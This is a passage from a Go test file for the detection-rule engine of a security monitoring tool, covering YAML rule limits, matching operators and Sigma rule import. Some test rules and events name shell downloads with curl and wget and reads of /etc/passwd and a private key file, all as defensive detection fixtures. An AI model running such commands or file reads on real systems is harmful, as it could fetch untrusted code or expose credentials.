package detection

import (
	"bytes"
	"context"
	"encoding/json"
	"errors"
	"go/parser"
	"go/token"
	"os"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/lilfrogdev/vulnfrog/internal/ebpf"
	"github.com/lilfrogdev/vulnfrog/internal/logstore"
	"github.com/lilfrogdev/vulnfrog/internal/models"
	"gopkg.in/yaml.v3"
)

func mustCompile(t *testing.T, rules ...Rule) *Engine {
	t.Helper()
	engine, err := CompileRules(rules)
	if err != nil {
		t.Fatalf("CompileRules failed: %v", err)
	}
	return engine
}

func ruleIDs(matches []RuleMatch) []string {
	out := make([]string, len(matches))
	for i, m := range matches {
		out[i] = m.RuleID
	}
	return out
}

func hasRule(matches []RuleMatch, id string) bool {
	for _, m := range matches {
		if m.RuleID == id {
			return true
		}
	}
	return false
}

func boolPtr(v bool) *bool { return &v }

func baseRule() Rule {
	return Rule{
		ID: "r1", Title: "t", Severity: models.SeverityHigh, Source: SourceLogs,
		Condition: Condition{Field: "actor", Op: OpEq, Value: "root"},
	}
}

func TestNoRegexpImports(t *testing.T) {
	entries, err := os.ReadDir(".")
	if err != nil {
		t.Fatalf("readdir: %v", err)
	}
	fset := token.NewFileSet()
	for _, entry := range entries {
		if entry.IsDir() || !strings.HasSuffix(entry.Name(), ".go") {
			continue
		}
		file, err := parser.ParseFile(fset, entry.Name(), nil, parser.ImportsOnly)
		if err != nil {
			t.Fatalf("parse %s: %v", entry.Name(), err)
		}
		for _, imp := range file.Imports {
			path := strings.Trim(imp.Path.Value, "\"")
			if path == "regexp" {
				t.Fatalf("%s imports forbidden package regexp", entry.Name())
			}
		}
	}
}

func TestPreflightRejectsAbuse(t *testing.T) {
	valid := func() string {
		return "id: r1\ntitle: t\nseverity: high\nsource: logs\ncondition:\n  field: actor\n  op: eq\n  value: root"
	}
	var depth strings.Builder
	for i := 0; i < 34; i++ {
		depth.WriteString("a:\n")
		depth.WriteString(strings.Repeat("  ", i+1))
	}
	depth.WriteString("b: 1\n")
	var manyKeys strings.Builder
	for i := 0; i < 65; i++ {
		manyKeys.WriteString("k" + string(rune('a'+i%26)) + strings.Repeat("x", i/26) + ": 1\n")
	}
	var manySeq strings.Builder
	manySeq.WriteString("list:\n")
	for i := 0; i < 513; i++ {
		manySeq.WriteString("  - x\n")
	}
	var manyDocs strings.Builder
	for i := 0; i < 257; i++ {
		manyDocs.WriteString("id: x\n---\n")
	}
	cases := []struct {
		name string
		raw  string
	}{
		{"oversized_input", strings.Repeat("a", MaxRuleYAMLBytes+1)},
		{"alias", "a: &x 1\nb: *x\n"},
		{"merge_key", "a: 1\n<<: 2\n"},
		{"merge_tag", "a: 1\nb: !!merge 2\n"},
		{"duplicate_key", "id: a\nid: b\n"},
		{"non_string_key", "1: a\n"},
		{"control_key", "\"a\\x01b\": 1\n"},
		{"unsupported_tag", "a: !!binary aGVsbG8=\n"},
		{"oversized_scalar", "a: " + strings.Repeat("x", MaxScalarLen+1) + "\n"},
		{"too_many_keys", manyKeys.String()},
		{"too_many_sequence_items", manySeq.String()},
		{"too_deep", depth.String()},
		{"too_many_docs", manyDocs.String()},
		{"malformed_trailing_doc", valid() + "\n---\n: bad\n"},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			if _, err := ParseRulesYAML([]byte(tc.raw)); err == nil {
				t.Fatalf("expected ParseRulesYAML error for %s", tc.name)
			}
		})
	}
}

func TestParseRulesYAMLStructure(t *testing.T) {
	if _, err := ParseRulesYAML(nil); err == nil {
		t.Fatal("empty input must fail")
	}
	if _, err := ParseRulesYAML([]byte("rules: []\n")); err == nil {
		t.Fatal("empty ruleset wrapper must fail")
	}
	ambiguous := "rules:\n  - id: a\ntitle: t\nseverity: high\nsource: logs\ncondition:\n  field: actor\n  op: eq\n  value: x\n"
	if _, err := ParseRulesYAML([]byte(ambiguous)); err == nil {
		t.Fatal("ambiguous wrapper and rule keys must fail")
	}
	unknown := "id: a\ntitle: t\nseverity: high\nsource: logs\nextra: 1\ncondition:\n  field: actor\n  op: eq\n  value: x\n"
	if _, err := ParseRulesYAML([]byte(unknown)); err == nil {
		t.Fatal("unknown rule field must fail")
	}
	raw := `rules:
  - id: a
    title: first
    severity: high
    source: logs
    condition:
      field: actor
      op: eq
      value: root
---
id: b
title: second
severity: low
source: runtime
condition:
  field: uid
  op: eq
  value: 0
`
	rules, err := ParseRulesYAML([]byte(raw))
	if err != nil {
		t.Fatalf("ParseRulesYAML: %v", err)
	}
	if len(rules) != 2 || rules[0].ID != "a" || rules[1].ID != "b" {
		t.Fatalf("unexpected rules: %+v", rules)
	}
	tooLongID := baseRule()
	tooLongID.ID = strings.Repeat("x", 300)
	if err := ValidateRule(tooLongID); err == nil {
		t.Fatal("oversized id should fail validation")
	}
}

func TestValidateRuleErrors(t *testing.T) {
	base := Rule{
		ID: "r1", Title: "t", Severity: models.SeverityHigh, Source: SourceLogs,
		Condition: Condition{Field: "actor", Op: OpEq, Value: "root"},
	}
	if err := ValidateRule(base); err != nil {
		t.Fatalf("base rule invalid: %v", err)
	}
	bad := []Rule{
		func() Rule { r := base; r.ID = ""; return r }(),
		func() Rule { r := base; r.Title = ""; return r }(),
		func() Rule { r := base; r.Severity = "bogus"; return r }(),
		func() Rule { r := base; r.Source = "other"; return r }(),
		func() Rule { r := base; r.Condition = Condition{}; return r }(),
		func() Rule {
			r := base
			r.Condition = Condition{Field: "actor", Op: OpIn, Values: nil}
			return r
		}(),
		func() Rule {
			r := base
			r.Condition = Condition{Field: "actor", Op: OpIn, Values: make([]string, MaxInValues+1)}
			return r
		}(),
		func() Rule {
			r := base
			r.Condition = Condition{Field: "client_port", Op: OpGt, Value: "not-a-number"}
			return r
		}(),
		func() Rule {
			r := base
			r.Condition = Condition{Field: "path", Op: OpGlob, Value: strings.Repeat("*", MaxGlobWildcards+1)}
			return r
		}(),
		func() Rule {
			r := base
			r.Condition = Condition{Field: "path", Op: OpGlob, Value: strings.Repeat("a", MaxGlobPatternLen+1)}
			return r
		}(),
		func() Rule {
			r := base
			r.Condition = Condition{Field: "actor", Op: OpEq, Value: "root", All: []Condition{{Field: "x", Op: OpExists}}}
			return r
		}(),
		func() Rule {
			r := base
			r.Condition = Condition{Field: "actor", Op: OpEq, Value: "root"}
			for i := 0; i < MaxConditionDepth; i++ {
				not := r.Condition
				r.Condition = Condition{Not: &not}
			}
			return r
		}(),
	}
	for i, r := range bad {
		if err := ValidateRule(r); err == nil {
			t.Fatalf("case %d: expected validation error", i)
		}
	}
	// Max depth is allowed.
	cond := Condition{Field: "actor", Op: OpEq, Value: "root"}
	for i := 1; i < MaxConditionDepth; i++ {
		inner := cond
		cond = Condition{Not: &inner}
	}
	depthRule := base
	depthRule.Condition = cond
	if err := ValidateRule(depthRule); err != nil {
		t.Fatalf("depth 8 must be allowed: %v", err)
	}
}

func TestRuleOperatorsAndMissingFields(t *testing.T) {
	rules := []Rule{
		{
			ID: "log-all", Title: "log all", Severity: models.SeverityHigh, Source: SourceLogs,
			Condition: Condition{All: []Condition{
				{Field: "actor", Op: OpEq, Value: "root"},
				{Field: "src_ip", Op: OpStartsWith, Value: "10."},
				{Field: "category", Op: OpIn, Values: []string{"ssh", "sudo"}},
				{Field: "message", Op: OpEndsWith, Value: "failed"},
				{Field: "process", Op: OpContains, Value: "ssh"},
				{Field: "fields.extra", Op: OpExists, Value: true},
				{Field: "fields.gone", Op: OpExists, Value: false},
			}},
		},
		{
			ID: "log-ne", Title: "not root", Severity: models.SeverityLow, Source: SourceLogs,
			Condition: Condition{Field: "actor", Op: OpNe, Value: "root"},
		},
		{
			ID: "log-cased", Title: "cased", Severity: models.SeverityLow, Source: SourceLogs,
			Condition: Condition{Field: "actor", Op: OpEq, Value: "Root", CaseInsensitive: true},
		},
		{
			ID: "log-glob", Title: "glob", Severity: models.SeverityLow, Source: SourceLogs,
			Condition: Condition{Field: "message", Op: OpGlob, Value: "a?c*d"},
		},
	}
	engine := mustCompile(t, rules...)
	ev := models.SecurityLogEvent{
		Source: "syslog", Actor: "root", SrcIP: "10.1.2.3", Category: "ssh",
		Message: "login failed", Process: "sshd", Fields: map[string]string{"extra": "1"},
	}
	matches := engine.EvaluateLog(ev)
	if !hasRule(matches, "log-all") || !hasRule(matches, "log-cased") {
		t.Fatalf("expected matches, got %v", ruleIDs(matches))
	}
	empty := models.SecurityLogEvent{Source: "syslog", Actor: "", Category: "ssh"}
	if hasRule(engine.EvaluateLog(empty), "log-ne") {
		t.Fatal("ne must not match an absent field")
	}
	other := empty
	other.Actor = "admin"
	if !hasRule(engine.EvaluateLog(other), "log-ne") {
		t.Fatal("ne should match when field present and different")
	}
	unicodeEv := models.SecurityLogEvent{Source: "syslog", Message: "aécXXd"}
	if !hasRule(engine.EvaluateLog(unicodeEv), "log-glob") {
		t.Fatal("? should match one unicode rune")
	}
	emptyVal := models.SecurityLogEvent{Source: "syslog", Fields: map[string]string{"k": ""}}
	existsTrue := Rule{ID: "ex-true", Title: "ex", Severity: models.SeverityLow, Source: SourceLogs, Condition: Condition{Field: "fields.k", Op: OpExists, Value: true}}
	existsFalse := Rule{ID: "ex-false", Title: "ex", Severity: models.SeverityLow, Source: SourceLogs, Condition: Condition{Field: "fields.k", Op: OpExists, Value: false}}
	exEngine := mustCompile(t, existsTrue, existsFalse)
	if hasRule(exEngine.EvaluateLog(emptyVal), "ex-true") || !hasRule(exEngine.EvaluateLog(emptyVal), "ex-false") {
		t.Fatal("exists semantics for empty field value broken")
	}
}

func TestRuntimeNumericAndUIDPresence(t *testing.T) {
	rules := []Rule{
		{ID: "uid-root", Title: "root", Severity: models.SeverityHigh, Source: SourceRuntime, Condition: Condition{Field: "uid", Op: OpEq, Value: 0}},
		{ID: "pid-gt", Title: "pid", Severity: models.SeverityLow, Source: SourceRuntime, Condition: Condition{Field: "pid", Op: OpGt, Value: 0}},
		{ID: "port-gte", Title: "port", Severity: models.SeverityLow, Source: SourceRuntime, Condition: Condition{Field: "dest_port", Op: OpGte, Value: 443}},
	}
	engine := mustCompile(t, rules...)
	if !hasRule(engine.EvaluateRuntime(models.RuntimeEvent{Kind: "exec", Comm: "x", UID: 0}), "uid-root") {
		t.Fatal("programmatic root uid should be present")
	}
	missing := engine.EvaluateRuntimeWithFields(models.RuntimeEvent{Kind: "exec", Comm: "x"}, nil, false)
	if hasRule(missing, "uid-root") || hasRule(missing, "pid-gt") || hasRule(missing, "port-gte") {
		t.Fatalf("absent numeric fields must not match: %v", ruleIDs(missing))
	}
	if !hasRule(engine.EvaluateRuntimeWithFields(models.RuntimeEvent{Kind: "exec", Comm: "x"}, nil, true), "uid-root") {
		t.Fatal("known uid 0 should match")
	}
	badFields := map[string]string{"uid": "abc", "pid": "", "dest_port": "NaN"}
	bad := engine.EvaluateRuntimeWithFields(models.RuntimeEvent{Kind: "exec", Comm: "x"}, badFields, true)
	if hasRule(bad, "uid-root") || hasRule(bad, "pid-gt") || hasRule(bad, "port-gte") {
		t.Fatalf("malformed numeric fields must not match: %v", ruleIDs(bad))
	}
	goodFields := map[string]string{"uid": "0", "pid": "123", "dest_port": "443"}
	good := engine.EvaluateRuntimeWithFields(models.RuntimeEvent{Kind: "exec", Comm: "x"}, goodFields, true)
	if !hasRule(good, "uid-root") || !hasRule(good, "pid-gt") || !hasRule(good, "port-gte") {
		t.Fatalf("explicit numeric fields should match: %v", ruleIDs(good))
	}

	ebpfLog := models.SecurityLogEvent{
		Source: "ebpf", Category: "exec", Process: "bash",
		Fields: map[string]string{"uid": "0", "pid": "55", "dest_port": "bad", "comm": "bash", "extra": "v"},
	}
	logMatches := engine.EvaluateLog(ebpfLog)
	if !hasRule(logMatches, "uid-root") || !hasRule(logMatches, "pid-gt") || hasRule(logMatches, "port-gte") {
		t.Fatalf("ebpf log numeric semantics wrong: %v", ruleIDs(logMatches))
	}
	ebpfLog.Fields = map[string]string{"comm": "bash"}
	if got := engine.EvaluateLog(ebpfLog); len(got) != 0 {
		t.Fatalf("missing uid in ebpf log must not match root: %v", ruleIDs(got))
	}
	ebpfLog.Fields = map[string]string{"uid": "bad", "comm": "bash"}
	if got := engine.EvaluateLog(ebpfLog); len(got) != 0 {
		t.Fatalf("malformed uid in ebpf log must not match root: %v", ruleIDs(got))
	}
}

func TestDerivedProcArgsAndFieldsRetention(t *testing.T) {
	rules := []Rule{
		{ID: "args-full", Title: "args", Severity: models.SeverityLow, Source: SourceRuntime, Condition: Condition{Field: "args", Op: OpEq, Value: "/usr/bin/bash -c payload"}},
		{ID: "args-rest", Title: "proc args", Severity: models.SeverityLow, Source: SourceRuntime, Condition: Condition{Field: "proc_args", Op: OpEq, Value: "-c payload"}},
		{ID: "retained", Title: "retained", Severity: models.SeverityLow, Source: SourceRuntime, Condition: Condition{Field: "fields.extra", Op: OpEq, Value: "yes"}},
	}
	engine := mustCompile(t, rules...)
	ev := models.RuntimeEvent{Kind: "exec", Comm: "bash", Args: "/usr/bin/bash -c payload"}
	m := engine.EvaluateRuntime(ev)
	if !hasRule(m, "args-full") || !hasRule(m, "args-rest") {
		t.Fatalf("proc_args semantics wrong: %v", ruleIDs(m))
	}
	single := engine.EvaluateRuntime(models.RuntimeEvent{Kind: "exec", Comm: "bash", Args: "/usr/bin/bash"})
	if hasRule(single, "args-rest") {
		t.Fatal("proc_args should be absent without argv tail")
	}
	ebpfLog := models.SecurityLogEvent{
		Source: "ebpf", Fields: map[string]string{"args": "bash -c payload", "comm": "bash", "extra": "yes"},
	}
	m = engine.EvaluateLog(ebpfLog)
	if !hasRule(m, "args-rest") || !hasRule(m, "retained") {
		t.Fatalf("ebpf log should retain fields and runtime args: %v", ruleIDs(m))
	}
}

func TestHostContextSemantics(t *testing.T) {
	hostRule := Rule{ID: "host", Title: "host", Severity: models.SeverityLow, Source: SourceRuntime, Condition: Condition{Field: "in_container", Op: OpEq, Value: "false"}}
	containerRule := Rule{ID: "container", Title: "container", Severity: models.SeverityLow, Source: SourceRuntime, Condition: Condition{Field: "in_container", Op: OpEq, Value: "true"}}
	notHost := Rule{ID: "not-host", Title: "not host", Severity: models.SeverityLow, Source: SourceRuntime, Condition: Condition{Field: "in_container", Op: OpNe, Value: "false"}}
	engine := mustCompile(t, hostRule, containerRule, notHost)
	unset := models.RuntimeEvent{Kind: "exec", Comm: "sh", SensorMode: models.RuntimeModeCoreEBPF, PID: 42, Exe: "/bin/sh"}
	m := engine.EvaluateRuntime(unset)
	if hasRule(m, "host") || hasRule(m, "container") || hasRule(m, "not-host") {
		t.Fatalf("unset enrichment must match neither host nor container: %v", ruleIDs(m))
	}
	hostEv := unset
	hostEv.ContainerID = " host "
	if m := engine.EvaluateRuntime(hostEv); !hasRule(m, "host") || hasRule(m, "container") {
		t.Fatalf("host sentinel mismatch: %v", ruleIDs(m))
	}
	containerEv := unset
	containerEv.ContainerID = "abcdef123456"
	if m := engine.EvaluateRuntime(containerEv); !hasRule(m, "container") || hasRule(m, "host") || !hasRule(m, "not-host") {
		t.Fatalf("container id mismatch: %v", ruleIDs(m))
	}
	ctxEv := unset
	ctxFields := map[string]string{"host_context": "true"}
	if m := engine.EvaluateRuntimeWithFields(ctxEv, ctxFields, true); !hasRule(m, "host") || hasRule(m, "container") {
		t.Fatalf("positive host_context mismatch: %v", ruleIDs(m))
	}
	fieldHostEv := unset
	fieldHostEv.ContainerID = "abcdef123456"
	if m := engine.EvaluateRuntimeWithFields(fieldHostEv, map[string]string{"container_id": "host"}, true); !hasRule(m, "host") || hasRule(m, "container") {
		t.Fatalf("field host sentinel mismatch: %v", ruleIDs(m))
	}
	for _, fields := range []map[string]string{
		nil,
		{"container_id": "host"},
		{"host_context": "true"},
		{"container_id": "abcdef123456"},
	} {
		ev := models.SecurityLogEvent{Source: "ebpf", Category: "exec", Process: "sh", Fields: fields}
		m := engine.EvaluateLog(ev)
		shouldHost := fields != nil && (fields["container_id"] == "host" || fields["host_context"] == "true")
		shouldContainer := fields != nil && fields["container_id"] == "abcdef123456"
		if hasRule(m, "host") != shouldHost || hasRule(m, "container") != shouldContainer {
			t.Fatalf("ebpf log host context wrong for %+v: %v", fields, ruleIDs(m))
		}
	}
}

func TestGlobMatchingAndWorkBounds(t *testing.T) {
	if !matchGlob("a?c", "aéc", false, false) {
		t.Fatal("? should match one unicode rune")
	}
	if matchGlob("a??c", "aéc", false, false) {
		t.Fatal("two ? must not match one rune")
	}
	if !matchGlob("/usr/*", "/usr/bin/x", false, false) {
		t.Fatal("glob star should cross slash")
	}
	if matchGlob("/usr/*", "/usr/bin/x", false, true) {
		t.Fatal("path_glob star must not cross slash")
	}
	if !matchGlob("/usr/*", "/usr/bin", false, true) {
		t.Fatal("path_glob star should match segment")
	}
	if !matchGlob("ABC*", "abcdef", true, false) {
		t.Fatal("case insensitive glob failed")
	}
	if matchGlob(strings.Repeat("a", MaxGlobPatternLen+1), "a", false, false) {
		t.Fatal("oversized pattern must fail")
	}
	if matchGlob("*", strings.Repeat("a", MaxFieldValueLen+1), false, false) {
		t.Fatal("oversized value must fail")
	}
	if matchGlob("*a*a*a*a*a*a*a*b", strings.Repeat("a", MaxFieldValueLen), false, false) {
		t.Fatal("pathological glob should exceed work bounds and return false")
	}
	engine := mustCompile(t, Rule{
		ID: "path-glob", Title: "path", Severity: models.SeverityLow, Source: SourceRuntime,
		Condition: Condition{Field: "file_path", Op: OpPathGlob, Value: "/etc/*"},
	}, Rule{
		ID: "glob", Title: "glob", Severity: models.SeverityLow, Source: SourceRuntime,
		Condition: Condition{Field: "file_path", Op: OpGlob, Value: "/etc/*"},
	})
	nested := models.RuntimeEvent{Kind: "file_open", FilePath: "/etc/ssl/private.key"}
	if m := engine.EvaluateRuntime(nested); hasRule(m, "path-glob") || !hasRule(m, "glob") {
		t.Fatalf("runtime path glob semantics wrong: %v", ruleIDs(m))
	}
	direct := models.RuntimeEvent{Kind: "file_open", FilePath: "/etc/passwd"}
	if m := engine.EvaluateRuntime(direct); !hasRule(m, "path-glob") || !hasRule(m, "glob") {
		t.Fatalf("runtime direct glob mismatch: %v", ruleIDs(m))
	}
}

func TestCompileRulesImmutabilityAndConcurrency(t *testing.T) {
	enabled := true
	rule := Rule{
		ID: "immutable", Title: "immutable", Severity: models.SeverityHigh, Source: SourceLogs,
		Enabled: &enabled, MITREAttack: []string{"T1078"},
		Condition: Condition{Any: []Condition{
			{Field: "actor", Op: OpIn, Values: []string{"root", "admin"}},
			{Field: "message", Op: OpGlob, Value: "boom*"},
		}},
	}
	engine := mustCompile(t, rule)
	enabled = false
	rule.MITREAttack[0] = "T0000"
	rule.Condition.Any[0].Values[0] = "nobody"
	rule.Condition.Any = nil
	ev := models.SecurityLogEvent{Source: "syslog", Actor: "root"}
	matches := engine.EvaluateLog(ev)
	if len(matches) != 1 || matches[0].MITREAttack[0] != "T1078" {
		t.Fatalf("engine mutated through input rule or match: %+v", matches)
	}
	matches[0].MITREAttack[0] = "T9999"
	copied := engine.Rules()
	copied[0].MITREAttack[0] = "T8888"
	copied[0].Condition.Any[0].Values[0] = "evil"
	copied[0].Enabled = boolPtr(false)
	again := engine.EvaluateLog(ev)
	if len(again) != 1 || again[0].MITREAttack[0] != "T1078" {
		t.Fatalf("engine mutated through Rules or RuleMatch: %+v", again)
	}
	orig := engine.Rules()
	if !orig[0].IsEnabled() || orig[0].Condition.Any[0].Values[0] != "root" {
		t.Fatalf("engine state corrupted: %+v", orig[0])
	}

	var wg sync.WaitGroup
	for g := 0; g < 8; g++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			for i := 0; i < 200; i++ {
				got := engine.EvaluateLog(ev)
				if len(got) != 1 || got[0].RuleID != "immutable" {
					t.Errorf("unexpected concurrent match: %+v", got)
					return
				}
				cp := engine.Rules()
				cp[0].MITREAttack[0] = "T1111"
				cp[0].Condition.Any[0].Values[0] = "x"
			}
		}()
	}
	wg.Wait()
}

func TestSigmaImportAndEvaluation(t *testing.T) {
	raw := `title: Shell Exec
id: sigma-shell
description: shell spawned
level: high
status: test
tags:
  - attack.t1059.004
  - attack.execution
author: tester
logsource:
  category: process_creation
  product: linux
detection:
  selection_img:
    Image|endswith: 'sh'
  selection_args:
    CommandLine|contains:
      - 'curl'
      - 'wget'
  condition: selection_img and 1 of selection_*
---
title: Net Connect
id: sigma-net
level: critical
logsource:
  category: network_connection
  product: linux
detection:
  sel:
    DestinationIp|startswith: '203.0.'
    DestinationPort: '443'
  condition: sel
---
title: File Event
id: sigma-file
level: medium
logsource:
  category: file_event
detection:
  sel:
    TargetFilename|endswith: '.so'
  condition: sel
---
title: Firewall Logs
id: sigma-log
level: informational
logsource:
  category: firewall
detection:
  sel:
    process|startswith|cased: 'SSH'
    detail|contains|all:
      - 'alpha'
      - 'beta'
  condition: sel
`
	res, err := ImportSigmaYAML([]byte(raw))
	if err != nil {
		t.Fatalf("ImportSigmaYAML: %v", err)
	}
	if res.Imported != 4 || res.Skipped != 0 || len(res.Rules) != 4 {
		t.Fatalf("unexpected result: imported=%d skipped=%d rules=%d diags=%+v", res.Imported, res.Skipped, len(res.Rules), res.Diagnostics)
	}
	engine := mustCompile(t, res.Rules...)

	runtimeEv := models.RuntimeEvent{Kind: "exec", Comm: "bash", Exe: "/bin/bash", Args: "bash -c curl http://x"}
	m := engine.EvaluateRuntime(runtimeEv)
	if !hasRule(m, "sigma-shell") {
		t.Fatalf("process_creation rule did not match: %v", ruleIDs(m))
	}
	if hasRule(m, "sigma-net") || hasRule(m, "sigma-file") || hasRule(m, "sigma-log") {
		t.Fatalf("cross-source rule matched: %v", ruleIDs(m))
	}
	wrongKind := models.RuntimeEvent{Kind: "net_connect", Exe: "/bin/bash", Args: "bash -c curl x"}
	if hasRule(engine.EvaluateRuntime(wrongKind), "sigma-shell") {
		t.Fatal("process_creation must be wrapped with kind exec")
	}
	if !hasRule(engine.EvaluateRuntime(models.RuntimeEvent{Kind: "net_connect", DestIP: "203.0.113.9", DestPort: 443}), "sigma-net") {
		t.Fatal("network_connection rule did not match")
	}
	if !hasRule(engine.EvaluateRuntime(models.RuntimeEvent{Kind: "file_open", FilePath: "/tmp/lib.so"}), "sigma-file") {
		t.Fatal("file_event rule did not match")
	}
	logEv := models.SecurityLogEvent{Source: "syslog", Category: "firewall", Process: "SSHd", Fields: map[string]string{"detail": "alpha beta"}}
	if !hasRule(engine.EvaluateLog(logEv), "sigma-log") {
		t.Fatal("logs rule with cased and all modifiers did not match")
	}
	wrongCase := logEv
	wrongCase.Process = "sshd"
	if hasRule(engine.EvaluateLog(wrongCase), "sigma-log") {
		t.Fatal("cased modifier should be case sensitive")
	}
	wrongCat := logEv
	wrongCat.Category = "auth"
	if hasRule(engine.EvaluateLog(wrongCat), "sigma-log") {
		t.Fatal("logs rule should be wrapped with category")
	}
	rule := res.Rules[0]
	if rule.Source != SourceRuntime || rule.Category != "process_creation" || rule.Severity != models.SeverityHigh {
		t.Fatalf("unexpected rule metadata: %+v", rule)
	}
	if len(rule.MITREAttack) != 1 || rule.MITREAttack[0] != "T1059.004" {
		t.Fatalf("unexpected mitre tags: %+v", rule.MITREAttack)
	}
}

func TestSigmaWildcardsEscapesAndModifiers(t *testing.T) {
	raw := `title: Escaped Star
logsource:
  category: process_creation
detection:
  sel:
    CommandLine: 'echo \* now'
  condition: sel
---
title: Bare Glob
logsource:
  category: process_creation
detection:
  sel:
    CommandLine: 'curl *'
  condition: sel
---
title: Cased Contains
logsource:
  category: process_creation
detection:
  sel:
    Image|contains|cased: 'BASH'
  condition: sel
---
title: List All
logsource:
  category: process_creation
detection:
  sel:
    Image|endswith|all:
      - 'sh'
      - 'bash'
  condition: sel
`
	res, err := ImportSigmaYAML([]byte(raw))
	if err != nil {
		t.Fatalf("ImportSigmaYAML: %v", err)
	}
	if res.Imported != 4 || res.Skipped != 0 {
		t.Fatalf("unexpected import result: %+v", res)
	}
	engine := mustCompile(t, res.Rules...)
	lit := engine.EvaluateRuntime(models.RuntimeEvent{Kind: "exec", Comm: "x", Exe: "/bin/echo", Args: "echo * now"})
	if !hasRule(lit, "sigma-escaped-star") {
		t.Fatalf("escaped wildcard should match literal star: %v", ruleIDs(lit))
	}
	noLit := engine.EvaluateRuntime(models.RuntimeEvent{Kind: "exec", Comm: "x", Args: "echo x now"})
	if hasRule(noLit, "sigma-escaped-star") {
		t.Fatal("escaped wildcard must not act as a wildcard")
	}
	globEv := engine.EvaluateRuntime(models.RuntimeEvent{Kind: "exec", Comm: "x", Args: "curl http://189.1.1.1/x"})
	if !hasRule(globEv, "sigma-bare-glob") {
		t.Fatalf("bare wildcard should map to glob: %v", ruleIDs(globEv))
	}
	if hasRule(engine.EvaluateRuntime(models.RuntimeEvent{Kind: "exec", Comm: "x", Exe: "/bin/bash"}), "sigma-cased-contains") {
		t.Fatal("cased modifier should not match wrong case")
	}
	casedMatchEv := models.RuntimeEvent{Kind: "exec", Comm: "x", Exe: "/bin/BASH"}
	if !hasRule(engine.EvaluateRuntime(casedMatchEv), "sigma-cased-contains") {
		t.Fatal("cased contains did not match exact case")
	}
	allEv := engine.EvaluateRuntime(models.RuntimeEvent{Kind: "exec", Comm: "x", Exe: "/bin/bash"})
	if !hasRule(allEv, "sigma-list-all") {
		t.Fatalf("all modifier should require every value: %v", ruleIDs(allEv))
	}
	if hasRule(engine.EvaluateRuntime(models.RuntimeEvent{Kind: "exec", Comm: "x", Exe: "/bin/dash"}), "sigma-list-all") {
		t.Fatal("all modifier matched partial value list")
	}
}

func TestSigmaFailClosedModifiersAndConditions(t *testing.T) {
	cidrRule := `title: Net CIDR
logsource:
  category: network_connection
detection:
  sel:
    DestinationIp|cidr: '10.0.0.0/8'
  condition: sel
`
	res, err := ImportSigmaYAML([]byte(cidrRule))
	if err != nil {
		t.Fatalf("cidr import err: %v", err)
	}
	if res.Imported != 0 || res.Skipped != 1 {
		t.Fatalf("cidr should skip rule: %+v", res)
	}
	foundCIDR := false
	for _, d := range res.Diagnostics {
		if d.Code == "unsupported_modifier_cidr" && d.Severity == "warning" {
			foundCIDR = true
		}
	}
	if !foundCIDR {
		t.Fatalf("missing cidr warning: %+v", res.Diagnostics)
	}

	reRule := `title: Regex
logsource:
  category: process_creation
detection:
  sel:
    Image|re: '.*'
  condition: sel
`
	res, err = ImportSigmaYAML([]byte(reRule))
	if err != nil {
		t.Fatalf("re import err: %v", err)
	}
	if res.Imported != 0 || res.Skipped != 1 || len(res.Diagnostics) == 0 || res.Diagnostics[0].Code != "unsupported_modifier" || res.Diagnostics[0].Severity != "error" {
		t.Fatalf("re should fail closed: %+v", res)
	}

	base64Rule := `title: B64
logsource:
  category: process_creation
detection:
  sel:
    CommandLine|base64offset|contains: 'abc'
  condition: sel
`
	res, _ = ImportSigmaYAML([]byte(base64Rule))
	if res.Imported != 0 || res.Diagnostics[0].Code != "unsupported_modifier" {
		t.Fatalf("base64offset should fail closed: %+v", res)
	}

	incompat := `title: Incompat
logsource:
  category: process_creation
detection:
  sel:
    Image|startswith|endswith: 'sh'
  condition: sel
`
	res, _ = ImportSigmaYAML([]byte(incompat))
	if res.Imported != 0 || res.Diagnostics[0].Severity != "error" {
		t.Fatalf("incompatible modifiers should fail closed: %+v", res)
	}

	conditions := []struct {
		name string
		cond string
		code string
	}{
		{"unresolved", "missing_sel", "unresolved_selection"},
		{"trailing", "sel extra", "trailing_tokens"},
		{"pipe", "sel | count()", "unsupported_aggregation"},
		{"near", "near sel", "unsupported_aggregation"},
		{"unclosed", "(sel and", "invalid_condition"},
	}
	for _, tc := range conditions {
		t.Run(tc.name, func(t *testing.T) {
			raw := "title: Cond " + tc.name + "\nlogsource:\n  category: process_creation\ndetection:\n  sel:\n    Image: 'x'\n  condition: " + tc.cond + "\n"
			r, err := ImportSigmaYAML([]byte(raw))
			if err != nil {
				t.Fatalf("import error: %v", err)
			}
			if r.Imported != 0 || r.Skipped != 1 {
				t.Fatalf("expected skipped rule: %+v", r)
			}
			if len(r.Diagnostics) == 0 || r.Diagnostics[0].Code == "" {
				t.Fatalf("expected diagnostic: %+v", r.Diagnostics)
			}
			if tc.code != "" && r.Diagnostics[0].Code != tc.code {
				t.Fatalf("code=%q want %q detail=%q", r.Diagnostics[0].Code, tc.code, r.Diagnostics[0].Detail)
			}
		})
	}

	deepCond := strings.Repeat("(", 9) + "sel" + strings.Repeat(")", 9)
	raw := "title: Deep\nlogsource:\n  category: process_creation\ndetection:\n  sel:\n    Image: 'x'\n  condition: " + deepCond + "\n"
	res, _ = ImportSigmaYAML([]byte(raw))
	foundDepth := false
	for _, d := range res.Diagnostics {
		if d.Code == "condition_depth" {
			foundDepth = true
		}
	}
	if !foundDepth {
		t.Fatalf("expected condition_depth diagnostic: %+v", res.Diagnostics)
	}

	var vals []string
	for i := 0; i < MaxClausesPerRule+1; i++ {
		vals = append(vals, "v"+string(rune('a'+i%26))+strings.Repeat("x", i/26))
	}
	var seq strings.Builder
	for _, v := range vals {
		seq.WriteString("      - '" + v + "'\n")
	}
	clauseRaw := "title: Clauses\nlogsource:\n  category: process_creation\ndetection:\n  sel:\n    Image|contains:\n" + seq.String() + "  condition: sel\n"
	res, _ = ImportSigmaYAML([]byte(clauseRaw))
	foundClause := false
	for _, d := range res.Diagnostics {
		if d.Code == "clause_limit" {
			foundClause = true
		}
	}
	if res.Imported != 0 || !foundClause {
		t.Fatalf("expected clause_limit skip: imported=%d diags=%+v", res.Imported, res.Diagnostics)
	}
}

func TestSigmaIDsDiagnosticsAndAggregations(t *testing.T) {
	raw := `title: Duplicate
id: dup
level: low
logsource:
  category: process_creation
detection:
  a:
    Image: 'a'
  b:
    Image: 'b'
  c:
    Image: 'c'
  condition: all of them
unexpected_top: true
---
title: Duplicate
id: dup
level: low
logsource:
  category: process_creation
detection:
  sel:
    Image: 'x'
